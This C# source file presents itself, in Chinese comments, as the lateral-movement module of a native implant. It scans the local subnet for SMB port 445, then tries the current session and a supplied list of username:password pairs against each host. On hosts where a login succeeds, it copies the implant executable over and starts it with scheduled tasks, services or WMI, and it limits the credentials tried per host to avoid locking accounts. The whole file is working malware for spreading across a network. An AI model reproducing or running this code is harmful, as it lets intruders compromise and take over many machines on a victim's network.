// 倚天剑 C# 原生植入体：自动横向传播（lateral）。
//
// 流程：445 端口探测（或 hosts= 指定）→ 依次尝试当前登录会话与 creds 列表
// net use 登录 → 成功后用 Packs.SmbDeploy 投放本机 exe 并通过
// schtasks / sc / wmi 拉起。为避免账号锁定，单主机尝试的凭据数受限。
//
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof、?.。

using System;
using System.Collections.Generic;
using System.Net.Sockets;
using System.Text;
using System.Threading;

namespace Yj
{
    public static class Lateral
    {
        static string Str(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static int Int(Dictionary<string, object> a, string k, int dflt)
        {
            int n;
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null &&
                int.TryParse(v.ToString(), out n)) return n;
            return dflt;
        }

        static bool Bool(Dictionary<string, object> a, string k, bool dflt)
        {
            string v = Str(a, k, dflt ? "true" : "false").Trim().ToLowerInvariant();
            return !(v == "0" || v == "false" || v == "no" || v == "off");
        }

        static bool HasPort(string ip, int port, int timeoutMs)
        {
            var s = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
            try
            {
                IAsyncResult ar = s.BeginConnect(ip, port, null, null);
                return ar.AsyncWaitHandle.WaitOne(timeoutMs, false) && s.Connected;
            }
            catch (Exception) { return false; }
            finally { try { s.Close(); } catch (Exception) { } }
        }

        static List<string> Scan445(int timeoutMs)
        {
            var hits = new List<string>();
            string self = Util.PrimaryIp();
            if (self.Length == 0) return hits;
            int cut = self.LastIndexOf('.');
            if (cut <= 0) return hits;
            string b = self.Substring(0, cut);
            var queue = new Queue<string>();
            for (int i = 1; i < 255; i++) queue.Enqueue(b + "." + i);
            var lockObj = new object();
            var threads = new List<Thread>();
            for (int w = 0; w < 48; w++)
            {
                var t = new Thread(delegate ()
                {
                    while (true)
                    {
                        string ip;
                        lock (queue)
                        {
                            if (queue.Count == 0) return;
                            ip = queue.Dequeue();
                        }
                        if (HasPort(ip, 445, timeoutMs))
                            lock (lockObj) hits.Add(ip);
                    }
                });
                t.IsBackground = true;
                threads.Add(t);
                t.Start();
            }
            foreach (Thread t in threads) t.Join();
            hits.Sort();
            return hits;
        }

        static List<string[]> ParseCreds(string creds, string credsFile)
        {
            var lines = new List<string>();
            if (!string.IsNullOrEmpty(creds))
            {
                foreach (string x in creds.Split(new char[] { '\r', '\n', ';' },
                                                 StringSplitOptions.RemoveEmptyEntries))
                    if (x.Trim().Length > 0) lines.Add(x.Trim());
            }
            if (!string.IsNullOrEmpty(credsFile))
            {
                try
                {
                    foreach (string x in System.IO.File.ReadAllLines(credsFile))
                    {
                        string t = x.Trim();
                        if (t.Length > 0 && !t.StartsWith("#")) lines.Add(t);
                    }
                }
                catch (Exception) { }
            }
            var pairs = new List<string[]>();
            foreach (string line in lines)
            {
                int i = line.IndexOf(':');
                if (i > 0) pairs.Add(new string[] { line.Substring(0, i), line.Substring(i + 1) });
                else pairs.Add(new string[] { line, "" });
            }
            return pairs;
        }

        public static void Cmd(string cwd, Dictionary<string, object> args,
                               Executor.EmitFn emit)
        {
            int maxHosts = Int(args, "max_hosts", 16);
            int maxCreds = Int(args, "max_creds", 12);
            int timeoutMs = Int(args, "timeout_ms", 400);
            string method = Str(args, "method", "auto").Trim();
            bool useCurrent = Bool(args, "current", true);
            var pairs = ParseCreds(Str(args, "creds", ""), Str(args, "creds_file", ""));
            if (useCurrent) pairs.Insert(0, new string[] { "", "" });
            if (pairs.Count > maxCreds) pairs = pairs.GetRange(0, maxCreds);

            var targets = new List<string>();
            string hostsArg = Str(args, "hosts", "").Trim();
            if (hostsArg.Length > 0)
            {
                foreach (string x in hostsArg.Split(new char[] { ',', ';', ' ', '\t' },
                                                    StringSplitOptions.RemoveEmptyEntries))
                    targets.Add(x.Trim());
            }
            else
            {
                targets = Scan445(timeoutMs);
            }
            if (targets.Count > maxHosts) targets = targets.GetRange(0, maxHosts);

            var sb = new StringBuilder();
            sb.Append("横向扫描：目标 ").Append(targets.Count)
              .Append(" 台，凭据 ").Append(pairs.Count).Append(" 组\n\n");
            int success = 0;
            foreach (string host in targets)
            {
                bool hosted = false;
                foreach (string[] pair in pairs)
                {
                    var notes = new StringBuilder();
                    bool ok = false;
                    try { ok = Packs.SmbDeploy(host, pair[0], pair[1], method, notes); }
                    catch (Exception ex) { notes.Append("异常: ").Append(ex.Message).Append("\n"); }
                    string who = pair[0].Length > 0 ? pair[0] : "<current>";
                    sb.Append(host).Append("  ").Append(who.PadRight(18))
                      .Append(ok ? "OK" : "fail").Append("\n");
                    if (ok)
                    {
                        sb.Append(notes);
                        hosted = true;
                        success++;
                        break;
                    }
                }
                if (!hosted) sb.Append(host).Append("  无可用凭据\n");
            }
            sb.Append("\n完成：成功 ").Append(success).Append("/").Append(targets.Count)
              .Append(" 台\n");
            emit(Encoding.UTF8.GetBytes(sb.ToString()), true, success > 0 ? 0 : 3);
        }
    }
}
